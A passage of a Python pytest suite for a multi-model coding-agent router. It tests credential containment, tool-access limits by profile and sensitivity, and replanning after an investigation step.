        ("acceptEdits" in one["arguments"], "mcp__tools" in one["arguments"]) for one in started
    } == {
        (True, True),
        (False, False),
    }
    [writer] = [one for one in started if "acceptEdits" in one["arguments"]]
    [configured] = [
        json.loads(file["text"])
        for file in writer["files"].values()
        if '"mcpServers"' in str(file["text"])
    ]
    # One server, the relay to the run's broker: neither the gateway's address nor a credential.
    [(name, server)] = configured["mcpServers"].items()
    assert name == "tools" and server["type"] == "stdio"
    assert server["args"][:2] == ["-I", "-S"] and server["args"][2].endswith("/relay.py")
    assert url not in json.dumps(configured) and "env" not in server
    # The dispatch's socket was gone with the dispatch.
    assert not Path(server["args"][3]).exists()
    assert not person.calls


def test_sources_held_above_what_the_project_may_read_are_given_to_no_dispatch(
    tmp_path: Path,
) -> None:
    person = gateway(PERSON, deferred=True)
    with http(person, None) as url:
        here = machine(tmp_path, person=url, grant={"source_sensitivity": "confidential"})
        submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
        here.run(submitted.run_id)
        result = here.served.result(submitted.run_id)
    assert result.status == "completed", (result.blockers, result.error)
    assert not [one for one in _clients_started(here) if "mcp__tools" in one["arguments"]]
    assert not person.calls


def test_a_vault_credential_reaches_the_person_s_source_and_nothing_the_run_keeps(
    tmp_path: Path, caplog: pytest.LogCaptureFixture
) -> None:
    """Read by the operator's program for the broker's call, sent to the source as its bearer,
    and nowhere else: not in the ledger, the audit, a log, the result, a progress message,
    the client's environment or files, or anything else the run left (ADR 0027)."""
    program = vault_program(tmp_path / "vault")
    person = gateway(PERSON, deferred=True)
    call = {"name": "openviking__read", "arguments": {"uri": "viking://resources/acme/a.md"}}

    def bound(bindings: dict[str, Any]) -> None:
        bindings["endpoints"][0]["credential"] = VAULT_REFERENCE
        bindings["vault"] = {"program": str(program)}

    with http(person, VAULT_VALUE) as url:
        here = machine(tmp_path / "machine", person=url, bound=bound, writer={"calls": [call]})
        with caplog.at_level(logging.DEBUG):
            submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
            here.run(submitted.run_id)
            result = here.served.result(submitted.run_id)
            status = here.served.status(submitted.run_id)
    assert result.status == "completed", (result.blockers, result.error)
    # The writer's client called through the relay, and the broker made the call with the
    # value the program printed.
    [answers] = [json.loads(line) for line in _called(here.program)]
    assert answers[-1]["result"]["isError"] is False
    assert ("openviking__read", call["arguments"]) in person.calls
    assert person.presented and set(person.presented) == {f"Bearer {VAULT_VALUE}"}
    assert vault_seen(program)
    # Nowhere else: every file under the machine (the ledger and its journal, the audit, the
    # run's directories, the logs, the client's notes of its environment and files, the
    # checkout), the result, the status and its progress, and the log.
    marker = VAULT_VALUE.encode()
    holding = [
        path
        for path in (tmp_path / "machine").rglob("*")
        if path.is_file() and not path.is_symlink() and marker in path.read_bytes()
    ]
    assert holding == []
    assert VAULT_VALUE not in result.model_dump_json() + status.model_dump_json()
    assert VAULT_VALUE not in caplog.text
    assert all(VAULT_VALUE not in json.dumps(one) for one in clients.seen(here.program))


def test_a_model_s_vault_key_is_refused_and_its_program_is_not_run(tmp_path: Path) -> None:
    """A run gives a model's key to its client, in its environment: a vault value goes to no
    other program, so a ``vault:`` key is not read at all, whatever the bindings (ADR 0027)."""
    program = vault_program(tmp_path / "vault", "print('a-key-of-the-store-0001')\n")
    here = machine(
        tmp_path / "machine",
        bound=lambda bindings: bindings.update(vault={"program": str(program)}),
    )
    [keyed] = [
        entry
        for entry in here.configuration.snapshot.registry.models
        if entry.auth.mode == "api_key"
    ]
    assert keyed.auth.credential.startswith("vault:")
    with pytest.raises(CredentialError) as refused:
        here.executor._keys(keyed)
    assert str(refused.value) == GIVEN_AWAY
    assert vault_seen(program) == []


def _called(program: Path) -> list[str]:
    notes = program.with_name(program.name + ".called")
    return notes.read_text(encoding="utf-8").splitlines() if notes.exists() else []


#: Rules of the fixtures that give a writer nothing to read: the readers' monitoring alone.
MONITORING = [
    rule
    for rule in _fixture("TrustedPolicy", "acme-with-tools.yaml")["tools"]
    if rule["capability"] == "monitoring-read"
]


@pytest.mark.parametrize(
    "changed",
    [
        # The person's gateway is bound for the readers alone.
        {"person_profiles": ["planner", "reviewer"]},
        # The rules leave the writer's profile nothing it may read.
        {"rules": MONITORING},
        # The sources hold more than the project may read: its terms count no tools.
        {"grant": {"source_sensitivity": "confidential"}},
    ],
    ids=["bound-for-others", "nothing-to-read", "above-the-ceiling"],
)
def test_a_dispatch_is_given_no_tools_its_profile_may_not_read(
    tmp_path: Path, changed: dict[str, Any]
) -> None:
    person = gateway(PERSON, deferred=True)
    with http(person, None) as url:
        here = machine(tmp_path, person=url, **changed)
        submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
        here.run(submitted.run_id)
        result = here.served.result(submitted.run_id)
    assert result.status == "completed", (result.blockers, result.error)
    assert not [one for one in _clients_started(here) if "mcp__tools" in one["arguments"]]
    assert not person.calls


def test_the_classifier_is_given_no_tools_whatever_is_bound(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Only a run's children read the person's sources: the classifier answers from what it is
    told, even where a source is bound for every profile."""
    monkeypatch.setattr(Tools, "reached", lambda self, profile: True)
    person = gateway(PERSON, deferred=True)
    with http(person, None) as url:
        here = machine(tmp_path, person=url)
        submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
        here.run(submitted.run_id)
        result = here.served.result(submitted.run_id)
    assert result.status == "completed", (result.blockers, result.error)
    given = [one for one in _clients_started(here) if "mcp__tools" in one["arguments"]]
    assert [("acceptEdits" in one["arguments"]) for one in given] == [True]


def _terms_of_desks(monkeypatch: pytest.MonkeyPatch) -> list[Callable[[], Any]]:
    """The terms each desk's broker is given, as the executor made them."""
    terms: list[Callable[[], Any]] = []
    made = Tools.desk

    def desk(self: Tools, caller: Any, now: Callable[[], Any], *more: Any) -> Any:
        terms.append(now)
        return made(self, caller, now, *more)

    monkeypatch.setattr(Tools, "desk", desk)
    return terms


def test_a_dispatch_s_tools_are_refused_everything_once_its_run_is_cancelled(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    terms = _terms_of_desks(monkeypatch)
    person = gateway(PERSON, deferred=True)
    cancel = threading.Event()
    with http(person, None) as url:
        here = machine(tmp_path, person=url)
        submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
        here.run(submitted.run_id, cancel)
    [held] = terms
    assert held().admitted and held().rules
    cancel.set()
    # The run is not admitted any more: the broker calls nothing for it.
    assert not held().admitted and not held().rules


def test_a_dispatch_s_tools_read_nothing_once_its_sources_are_held_above_the_ceiling(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The ceiling is asked at every call, not only when the dispatch was given its tools: an
    operator who says the sources hold more than the project may read takes them away."""
    terms = _terms_of_desks(monkeypatch)
    person = gateway(PERSON, deferred=True)
    with http(person, None) as url:
        here = machine(tmp_path, person=url)
        submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
        here.run(submitted.run_id)
    [held] = terms
    assert held().admitted and held().rules
    trusted = here.directory / TRUSTED_POLICY_FILE
    document = yaml.safe_load(trusted.read_text(encoding="utf-8"))
    document["version"] = "99"
    document["grants"][0]["source_sensitivity"] = "restricted"
    _yaml(trusted, document)
    assert not held().admitted and not held().rules


def test_a_dispatch_whose_tools_cannot_be_made_runs_without_them(tmp_path: Path) -> None:
    """The log of the calls cannot be opened: the dispatch is made, and given no tools."""
    person = gateway(PERSON, deferred=True)
    with http(person, None) as url:
        here = machine(tmp_path, person=url)
        (here.state / "tool-calls.jsonl").mkdir(parents=True)
        submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
        here.run(submitted.run_id)
        result = here.served.result(submitted.run_id)
    assert result.status == "completed", (result.blockers, result.error)
    assert not [one for one in _clients_started(here) if "mcp__tools" in one["arguments"]]
    assert not [path for path in here.state.rglob("*.tools")]


def test_a_dispatch_whose_tools_have_no_thread_goes_on_without_them(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A desk whose listener cannot be started is one that could not be made: the dispatch
    goes on without tools, and nothing of the desk's is left behind."""
    import threading

    start = threading.Thread.start
    places: list[Path] = []
    made = Tools.desk

    def desk(self: Tools, caller: Any, now: Callable[[], Any], *more: Any) -> Any:
        found = made(self, caller, now, *more)
        places.append(found.directory)
        return found

    def started(self: threading.Thread) -> None:
        if self.name == "tools-desk":
            raise RuntimeError("can't start new thread")
        start(self)

    monkeypatch.setattr(Tools, "desk", desk)
    monkeypatch.setattr(threading.Thread, "start", started)
    person = gateway(PERSON, deferred=True)
    with http(person, None) as url:
        here = machine(tmp_path, person=url)
        submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
        here.run(submitted.run_id)
        result = here.served.result(submitted.run_id)
    assert result.status == "completed", (result.blockers, result.error)
    assert places and not any(place.exists() for place in places)


def test_a_dispatch_whose_tools_directory_is_taken_leaves_it_as_it_was(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A desk that could not be entered made nothing, and nothing is removed for it."""
    from agent_router.tools.desk import Desk

    made = Tools.desk
    taken: list[Path] = []
    ended: list[Desk] = []

    def desk(self: Tools, caller: Any, now: Callable[[], Any], *more: Any) -> Any:
        found = made(self, caller, now, *more)
        found.directory.mkdir(parents=True)
        (found.directory / "kept").write_text("someone else's\n")
        taken.append(found.directory)
        return found

    leave = Desk.__exit__

    def exit_(self: Desk, *rest: Any) -> None:
        ended.append(self)
        leave(self, *rest)

    monkeypatch.setattr(Tools, "desk", desk)
    monkeypatch.setattr(Desk, "__exit__", exit_)
    person = gateway(PERSON, deferred=True)
    with http(person, None) as url:
        here = machine(tmp_path, person=url)
        submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
        here.run(submitted.run_id)
        result = here.served.result(submitted.run_id)
    assert result.status == "completed", (result.blockers, result.error)
    assert taken and all((place / "kept").read_text() == "someone else's\n" for place in taken)
    assert ended == []


# --- planning again after an investigation (ADR 0025) -----------------------------------------

GREET = (
    'def greet(name):\n    return "Helo, " + name + "!"\n\n\n'
    'if __name__ == "__main__":\n    print(greet("world"))\n'
)
GREETED = (
    'import argparse\n\n\ndef greet(name):\n    return "Helo, " + name + "!"\n\n\n'
    'if __name__ == "__main__":\n    parser = argparse.ArgumentParser()\n'
    '    parser.add_argument("--name", default="world")\n'
    "    print(greet(parser.parse_args().name))\n"
)
#: What the investigator reports. Only a question that was shown its report holds it.
FOUND_GREET = "FOUND-GREET: greet.py is at the repository's root and parses no arguments."
#: The pilot's first plan: the planner cannot see the repository, so it looks first.
LOCATE = _plan(_reader("locate-greet", "LOCATE: find greet.py. Do not modify anything."))
#: What a planner shown the report plans.
NAME = _plan(
    {
        **_writer("add-name", "NAME: add a --name option to greet.py, default world."),
        "write_scope": ["greet.py"],
    }
)
ASKED = "add a --name option to greet.py"


def _pilot(
    base: Path,
    *,
    again: dict[str, Any] = NAME,
    places: int | None = None,
    first: dict[str, Any] = LOCATE,
    codex_says: tuple[dict[str, Any], ...] = (),
    **more: Any,
) -> Machine:
    """The pilot of TCD-95 with stand-ins, in a git checkout: the first planner plans one
    investigator, which finds the file; a planner shown its report plans ``again``. Review
    starts at low, so no request goes the direct path, and Codex reviews Claude's work.
    ``codex_says``: what else Codex answers, before all that; ``more`` goes to ``machine``."""
    here = machine(
        base,
        writes={},
        plan=first,
        plans_if=[{"seen": "FOUND-GREET", "plan": again}],
        says_if=[{"seen": "LOCATE:", "says": FOUND_GREET}],
        writes_if=[{"seen": "NAME:", "writes": {"greet.py": GREETED}}],
        # Codex reviews, and reports what it found when it takes the investigation.
        codex={
            "out_if": [
                *codex_says,
                *REVIEWS["out_if"],
                {
                    "seen": "LOCATE:",
                    "out": [
                        clients.CODEX_STARTED,
                        clients.CODEX_TURN,
                        clients.codex_item("agent_message", text=FOUND_GREET),
                        clients.codex_done(),
                    ],
                },
            ]
        },
        review_from="low",
        **more,
    )
    (here.repository / "greet.py").write_text(GREET)
    _git(here.repository, "add", "greet.py")
    if places is not None:
        policy = yaml.safe_load((here.repository / POLICY_FILE).read_text(encoding="utf-8"))
        policy["budget"]["max_agent_runs"] = places
        _yaml(here.repository / POLICY_FILE, policy)
        _git(here.repository, "add", "-A")
    _git(here.repository, "commit", "-q", "-m", "greet")
    return here


def _planners(here: Machine) -> list[str]:
    """What each planner was asked, in order."""
    return [
        seen["input"]
        for seen in clients.seen(here.program)
        if seen["input"] and "PlanProposal" in seen["input"]
    ]


def test_a_change_the_planner_first_has_to_investigate_is_made(tmp_path: Path) -> None:
    """The pilot replayed (ADR 0025): the investigator finds the file, a second planner shown
    its report plans the change, a model of another manufacturer reviews it as the policy asks
    at the risk, and the delivery writes it into the checkout, uncommitted."""
    here = _pilot(tmp_path)
    submitted = here.served.submit(here.request(ASKED))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "completed", (result.blockers, result.error)
    assert result.investigation is not None and result.plan is not None
    assert [node.id for node in result.investigation.nodes] == ["locate-greet"]
    assert [node.id for node in result.plan.nodes] == ["add-name", "review"]
    assert _nodes(result) == [
        "classify",
        "plan",
        "locate-greet",
        "replan",
        "add-name",
        "review",
        "reassess",
    ]
    # Reviewed by Codex, of another manufacturer than Claude, which wrote it.
    (review,) = result.reviews
    assert review.reviewer.manufacturer == "openai" and review.opinion.verdict == "approve"
    assert {one.manufacturer for one in result.contributors} == {"anthropic"}
    # Written into the checkout, and not committed.
    assert result.delivery is not None and result.delivery.state == "applied"
    assert (here.repository / "greet.py").read_text() == GREETED
    assert _git(here.repository, "status", "--porcelain").strip() == "M greet.py"
    # The second planner was shown the report as material, and not the first plan's words.
    first, second = _planners(here)
    assert "FOUND-GREET" not in first
    assert "FOUND-GREET" in second and "LOCATE:" not in second
    assert '"tool_output"' in second
    # The writer was given the report too.
    (wrote,) = [
        seen["input"] for seen in clients.seen(here.program) if "NAME:" in (seen["input"] or "")
    ]
    assert "FOUND-GREET" in wrote
    # A restored copy reads the same; one that breaks a rule of the investigation does not.
    document = result.model_dump(mode="json")
    TaskResult.parse(document)
    looked, made = document["investigation"], document["plan"]
    writer = {**made["nodes"][0], "id": "locate-greet"}
    broken = {
        "investigation is of readers": {"investigation": {**looked, "nodes": [writer]}},
        "only when it writes": {"plan": {**made, "nodes": [{**looked["nodes"][0], "id": "x"}]}},
        "share an id": {
            "investigation": {**looked, "nodes": [{**looked["nodes"][0], "id": "review"}]}
        },
        "another run": {"investigation": {**looked, "run_id": "run_" + "0" * 32}},
        "only an execute run": {"investigation": {**looked, "mode": "plan"}},
        # A history the run did not have: a reader never dispatched, a plan no planner made.
        "no last dispatch that succeeded": {
            "investigation": {
                **looked,
                "nodes": [
                    *looked["nodes"],
                    {**looked["nodes"][0], "id": "unread", "depends_on": ["locate-greet"]},
                ],
            }
        },
        "last dispatch of 'plan'": {"investigation": {**looked, "origin": {"source": "direct"}}},
        "last dispatch of 'replan'": {
            "plan": {**made, "origin": {"source": "model", "model": "gpt-codex"}}
        },
    }
    for why, change in broken.items():
        with pytest.raises(ValidationError, match=why):
            TaskResult.parse({**document, **change})
    # The planner asked again is a dispatch of its own, never a retry or fallback of the first:
    # what the run did is counted as it was.
    ended = here.budgets.account(result.run_id).ended
    assert ended is not None
    event = ended.event
    assert (event.dispatches, event.retries, event.revisions, event.fallbacks) == (7, 0, 0, 0)
    # The stages are in order: the investigation after the first planner, which the contract
    # holds a result to before the journey check is shown it.
    assert harness.schedule_problems(result, 5) == []
    classified = next(one for one in document["agent_runs"] if one["node"] == "classify")
    early = [
        {**one, "started_at": classified["started_at"], "finished_at": classified["finished_at"]}
        if one["node"] == "locate-greet"
        else one
        for one in document["agent_runs"]
    ]
    with pytest.raises(ValidationError, match="'plan' ends before the work of the plan it made"):
        TaskResult.parse({**document, "agent_runs": early})


def test_a_second_plan_without_a_writer_answers_with_the_reports(tmp_path: Path) -> None:
    """A planner shown the report plans nothing to change: the report is the answer, and the
    second plan is not carried out."""
    looked = _plan(_reader("look-again", "LOOK-AGAIN: read greet.py once more."))
    here = _pilot(tmp_path, again=looked)
    submitted = here.served.submit(here.request("Where is greet.py?"))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "completed", (result.blockers, result.error)
    assert result.investigation is None and result.patch is None and result.delivery is None
    assert result.plan is not None and [n.id for n in result.plan.nodes] == ["locate-greet"]
    assert result.answer is not None and result.answer.nodes == ("locate-greet",)
    assert "FOUND-GREET" in result.answer.text
    assert _nodes(result) == ["classify", "plan", "locate-greet", "replan"]
    assert (here.repository / "greet.py").read_text() == GREET
    ended = here.budgets.account(result.run_id).ended
    assert ended is not None
    event = ended.event
    assert (event.dispatches, event.retries, event.revisions, event.fallbacks) == (4, 0, 0, 0)
    # The plan of readers is the first planner's, never the one asked again.
    document = result.model_dump(mode="json")
    credited = {**document["plan"], "origin": {"source": "model", "model": "gpt-codex"}}
    with pytest.raises(ValidationError, match="last dispatch of 'plan'"):
        TaskResult.parse({**document, "plan": credited})
    # A proposal that changes nothing is not carried out, and needs no place of its own: the
    # four dispatches the run makes are enough.
    exact = _pilot(tmp_path / "four", again=looked, places=4)
    submitted = exact.served.submit(exact.request("Where is greet.py?"))
    exact.run(submitted.run_id)
    result = exact.served.result(submitted.run_id)
    assert result.status == "completed", (result.blockers, result.error)
    assert _nodes(result) == ["classify", "plan", "locate-greet", "replan"]


def test_a_run_that_cannot_afford_to_plan_again_ends_with_the_reports(tmp_path: Path) -> None:
    """A plan of readers needs a dispatch for the planner after them: with three, the first
    plan is turned down before anything starts. With four the investigation runs, and the
    second plan has no dispatches left: the run ends blocked with the report as its answer."""
    short = _pilot(tmp_path / "three", places=3)
    submitted = short.served.submit(short.request(ASKED))
    short.run(submitted.run_id)
    result = short.served.result(submitted.run_id)
    assert result.status == "blocked" and _nodes(result) == ["classify", "plan"]
    assert [blocker.code for blocker in result.blockers] == ["budget_exhausted"]
    assert "the planner after its readers one dispatch" in result.blockers[0].message
    four = _pilot(tmp_path / "four", places=4)
    submitted = four.served.submit(four.request(ASKED))
    four.run(submitted.run_id)
    result = four.served.result(submitted.run_id)
    assert result.status == "blocked"
    assert _nodes(result) == ["classify", "plan", "locate-greet", "replan"]
    assert [blocker.code for blocker in result.blockers] == ["budget_exhausted"]
    assert result.investigation is None and result.patch is None
    assert result.plan is not None and [n.id for n in result.plan.nodes] == ["locate-greet"]
    assert result.answer is not None and "FOUND-GREET" in result.answer.text
    assert (four.repository / "greet.py").read_text() == GREET


def test_reports_that_do_not_fit_the_context_are_not_shown_in_part(tmp_path: Path) -> None:
    """The reports are shown to the second planner whole or not at all: when they do not fit
    what the context left, no planner is asked again, and the run ends with them."""
    here = _pilot(tmp_path)
    submitted = here.served.submit(here.request(ASKED))
    spent = contexts.reported

    def larger(*arguments: Any, **named: Any) -> Any:
        raise contexts.NotAdmitted("they do not fit")

    with pytest.MonkeyPatch.context() as patched:
        patched.setattr(contexts, "reported", larger)
        here.run(submitted.run_id)
    assert contexts.reported is spent
    result = here.served.result(submitted.run_id)
    assert result.status == "blocked"
    assert [blocker.code for blocker in result.blockers] == ["context_unavailable"]
    assert _nodes(result) == ["classify", "plan", "locate-greet"]
    assert result.answer is not None and "FOUND-GREET" in result.answer.text


def test_a_restart_between_the_stages_ends_the_run_and_dispatches_nothing_again(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Stopped as the second planner is to be asked: the next supervisor ends the run as any
    run before its hand-over (ADR 0017), every dispatch and report on record."""
    made = planning.make_plan

    def stopped(*arguments: Any, **named: Any) -> Any:
        if named.get("investigation") is not None:
            raise _Stopped
        return made(*arguments, **named)

    monkeypatch.setattr(planning, "make_plan", stopped)
    here = _pilot(tmp_path)
    submitted = here.served.submit(here.request(ASKED))
    with pytest.raises(_Stopped):
        here.run(submitted.run_id)
    monkeypatch.setattr(planning, "make_plan", made)
    again = here.executor_again()
    again.salvage()
    here.ledger.recover(datetime.now(UTC), lambda *_: "unknown")
    again.reconcile()
    result = here.served.result(submitted.run_id)
    assert result.status == "failed" and result.error is not None
    assert result.error.code == "interrupted" and result.error.retryable
    assert _nodes(result) == ["classify", "plan", "locate-greet"]
    (located,) = [one for one in result.agent_runs if one.node == "locate-greet"]
    found = here.ledger.read_note(submitted.run_id, f"found/{located.agent_run_id}")
    assert found is not None and "FOUND-GREET" in found
    assert (here.repository / "greet.py").read_text() == GREET


def test_a_run_stopped_after_its_second_plan_s_hand_over_keeps_its_investigation(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The hand-over note keeps the investigation with the plan: a run ended from it after a
    restart says both."""
    undo = _stopped_after_the_patch(monkeypatch)
    here = _pilot(tmp_path)
    submitted = here.served.submit(here.request(ASKED))
    with pytest.raises(_Stopped):
        here.run(submitted.run_id)
    undo()
    again = here.executor_again()
    again.salvage()
    here.ledger.recover(datetime.now(UTC), lambda *_: "unknown")
    result = here.served.result(submitted.run_id)
    assert result.status == "blocked" and result.patch is not None
    assert result.investigation is not None
    assert [node.id for node in result.investigation.nodes] == ["locate-greet"]
    assert result.plan is not None and "add-name" in {node.id for node in result.plan.nodes}


def test_a_planner_s_reviewer_of_its_readers_reports_to_the_second_planner(
    tmp_path: Path,
) -> None:
    """A reviewer in a plan of readers is no review the gate demands: it reads and reports like
    them, and the second planner is shown its report too (ADR 0025). The result's reviews are
    the second plan's."""
    checked = _plan(
        _reader("locate-greet", "LOCATE: find greet.py. Do not modify anything."),
        {
            "id": "check-locate",
            "role": "reviewer",
            "title": "Check the search",
            "instructions": "Check what was found.",
            "write_scope": [],
            "capabilities": ["read-repo"],
            "depends_on": ["locate-greet"],
        },
    )
    here = _pilot(tmp_path, first=checked)
    submitted = here.served.submit(here.request(ASKED))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "completed", (result.blockers, result.error)
    assert _nodes(result) == [
        "classify",
        "plan",
        "locate-greet",
        "check-locate",
        "replan",
        "add-name",
        "review",
        "reassess",
    ]
    assert result.investigation is not None
    assert [node.id for node in result.investigation.nodes] == ["locate-greet", "check-locate"]
    at = {one.agent_run_id: one.node for one in result.agent_runs}
    assert [at[one.reviewer.agent_run_id] for one in result.reviews] == ["review"]
    first, second = _planners(here)
    assert "## Look at locate-greet" in second and "## Check the search" in second


def test_a_review_is_never_named_as_a_node_of_the_investigation(tmp_path: Path) -> None:
    """A dispatch is named by its node: the review the router adds to the second plan takes no
    name a node of the investigation has (ADR 0025)."""
    here = _pilot(tmp_path, first=_plan(_reader("review", "LOCATE: find greet.py.")))
    submitted = here.served.submit(here.request(ASKED))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "completed", (result.blockers, result.error)
    assert result.plan is not None and result.investigation is not None
    assert [node.id for node in result.plan.nodes] == ["add-name", "review-2"]
    assert _nodes(result) == [
        "classify",
        "plan",
        "review",
        "replan",
        "add-name",
        "review-2",
        "reassess",
    ]
    assert result.delivery is not None and result.delivery.state == "applied"


def test_a_planner_asked_again_on_another_model_is_no_fallback(tmp_path: Path) -> None:
    """The investigation raised the risk past the first planner's qualification: Codex plans
    the change. Its dispatch is the planner asked again (``replan``), not a fallback of the
    first planner, which succeeded, and the gate accepts the work (ADR 0025)."""

    def registry(document: dict[str, Any]) -> None:
        models = {model["id"]: model for model in document["models"]}
        sonnet, codex = models["claude-sonnet"], models["gpt-codex"]
        planner = next(one for one in sonnet["qualifications"] if one["role"] == "planner")
        codex["qualifications"].append(dict(planner))
        planner["max_risk"] = "low"

    here = _pilot(
        tmp_path,
        first=_plan(_reader("lookup", "LOCATE: find greet.py. FLOORWORD")),
        registry=registry,
        risk_floors=[
            {
                "id": "floor-word",
                "keywords": ["FLOORWORD"],
                "min_risk": "medium",
                "reason": "The investigation is judged at medium.",
            }
        ],
        codex_says=(
            {
                "seen": "PlanProposal",
                "out": [
                    clients.CODEX_STARTED,
                    clients.CODEX_TURN,
                    clients.codex_item("agent_message", text=json.dumps(NAME)),
                    clients.codex_done(),
                ],
            },
        ),
    )
    submitted = here.served.submit(here.request(ASKED))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "completed", (result.blockers, result.error)
    planners = [(one.node, one.model.registry_id, one.fallback_of) for one in result.agent_runs]
    assert ("plan", "claude-sonnet", None) in planners
    assert ("replan", "gpt-codex", None) in planners
    assert result.plan is not None and result.plan.origin.model == "gpt-codex"
    assert result.gate is not None and result.gate.decision == "accepted"
    assert result.delivery is not None and result.delivery.state == "applied"


def test_a_plan_of_readers_without_an_answer_is_not_planned_again(tmp_path: Path) -> None:
    """A plan of readers whose last steps said nothing has no answer (ADR 0023): no planner
    is asked again, whatever an earlier step reported, and the run ends as it did before ADR
    0025. Only a plan with an answer is planned again, so its answer is never lost."""
    for case, said in (("one-said", FOUND_GREET), ("none-said", "  ")):
        first = _plan(
            _reader("lookup", "LOCATE: find greet.py."),
            {**_reader("finish", "SILENT: read what was found."), "depends_on": ["lookup"]},
        )
        here = machine(
            tmp_path / case,
            plan=first,
            plans_if=[{"seen": "FOUND-GREET", "plan": NAME}],
            says_if=[{"seen": "SILENT:", "says": "  "}, {"seen": "LOCATE:", "says": said}],
            review_from="low",
        )
        submitted = here.served.submit(here.request(ASKED))
        here.run(submitted.run_id)
        result = here.served.result(submitted.run_id)
        assert result.status == "blocked", (case, result.blockers)
        assert [blocker.code for blocker in result.blockers] == ["no_change"], case
        assert result.answer is None and result.investigation is None
        assert _nodes(result) == ["classify", "plan", "lookup", "finish"], case


def test_a_retry_that_would_take_the_second_planner_s_place_is_refused_as_such(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The investigator's fallback would take the place kept for the planner after it: it is
    not dispatched, and the run says what the place is kept for (ADR 0025)."""
    original = machine

    def spent(*args: Any, **kwargs: Any) -> Machine:
        kwargs["codex"] = SPENT
        kwargs["registry"] = _codex_asked_too()
        return original(*args, **kwargs)

    monkeypatch.setitem(globals(), "machine", spent)
    drive, unsent = executing.drive, []

    def driven(*args: Any, **kwargs: Any) -> Any:
        finished = drive(*args, **kwargs)
        unsent.extend((one.attempt.node, one.why) for one in finished.unsent)
        return finished

    monkeypatch.setattr(executing, "drive", driven)
    here = _pilot(tmp_path, places=4)
    submitted = here.served.submit(here.request(ASKED))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "blocked"
    assert _nodes(result) == ["classify", "plan", "locate-greet"]
    (blocker,) = result.blockers
    assert blocker.code == "budget_exhausted"
    assert "no dispatch left for the steps the run owes and the planner after its readers" in (
        blocker.message
    )
    assert unsent == [
        (
            "locate-greet",
            "no place would be left for the steps the run owes and the planner after its readers",
        )
    ]


#: The digest master (1587725) gives the result of ``ledger-run-before-adr-0025.json``.
MASTER_DIGEST = "sha256:579aa1649686160ef33630e088a1af9ba2fdf9277afbd4e83958f066f99d1408"


def test_a_run_recorded_before_adr_0025_with_a_node_named_replan_still_reads() -> None:
    """A plan made before ADR 0025 may have a node named as the planner asked again: the run
    the release before recorded reads as it was, finished or still running
    (``tests/data/ledger-run-before-adr-0025.json``, written by master at 1587725)."""
    body = (ROOT / "tests" / "data" / "ledger-run-before-adr-0025.json").read_text()
    row = json.loads(body)
    finished = store._decode(body)
    assert finished.result is not None and finished.result.status == "completed"
    assert finished.result.roles()["replan"] is Role.INVESTIGATOR
    assert [(one.node, one.role) for one in finished.agent_runs.values()] == [
        ("classify", Role.CLASSIFIER),
        ("plan", Role.PLANNER),
        ("replan", Role.INVESTIGATOR),
    ]
    # Its digest is the one master gives it.
    assert finished.result.content_digest() == MASTER_DIGEST
    running = store._decode(
        json.dumps({**row, "result": None, "result_expires_at": None, "state": "running"})
    )
    assert running.result is None and len(running.agent_runs) == 3


def test_a_planner_asked_again_falls_back_from_an_answer_it_could_not_take(
    tmp_path: Path,
) -> None:
    """The planner asked again answers no plan: the next planner is asked, as for the first
    planner, and its plan is carried out, reviewed, accepted and delivered (ADR 0025)."""
    here = _pilot(
        tmp_path,
        again={"contract_version": "1", "nodes": []},
        registry=_codex_asked_too("planner"),
        codex_says=(
            {
                "seen": "PlanProposal",
                "out": [
                    clients.CODEX_STARTED,
                    clients.CODEX_TURN,
                    clients.codex_item("agent_message", text=json.dumps(NAME)),
                    clients.codex_done(),
                ],
            },
        ),
    )
    submitted = here.served.submit(here.request(ASKED))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "completed", (result.blockers, result.error)
    asked = [one for one in result.agent_runs if one.node == "replan"]
    assert [(one.model.registry_id, one.state) for one in asked] == [
        ("claude-sonnet", "succeeded"),
        ("gpt-codex", "succeeded"),
    ]
    assert asked[1].fallback_of == asked[0].agent_run_id
    assert result.plan is not None and result.plan.origin.model == "gpt-codex"
    assert result.gate is not None and result.gate.decision == "accepted"
    assert result.delivery is not None and result.delivery.state == "applied"
    # The plan is the last planner's: credited to the one before, it is no record of the run.
    document = result.model_dump(mode="json")
    sonnet = {**document["plan"], "origin": {"source": "model", "model": "claude-sonnet"}}
    with pytest.raises(ValidationError, match="last dispatch of 'replan'"):
        TaskResult.parse({**document, "plan": sonnet})
    assert harness.schedule_problems(result, 5) == []


def test_a_planner_asked_again_is_held_to_the_policy_s_retries(tmp_path: Path) -> None:
    """With no retries, the planner asked again is asked once: its answer is no plan, and the
    run ends with the investigation's answer and why (ADR 0025)."""
    here = _pilot(
        tmp_path,
        again={"contract_version": "1", "nodes": []},
        registry=_codex_asked_too("planner"),
        codex_says=(
            {
                "seen": "PlanProposal",
                "out": [
                    clients.CODEX_STARTED,
                    clients.CODEX_TURN,
                    clients.codex_item("agent_message", text=json.dumps(NAME)),
                    clients.codex_done(),
                ],
            },
        ),
    )
    trusted = here.directory / TRUSTED_POLICY_FILE
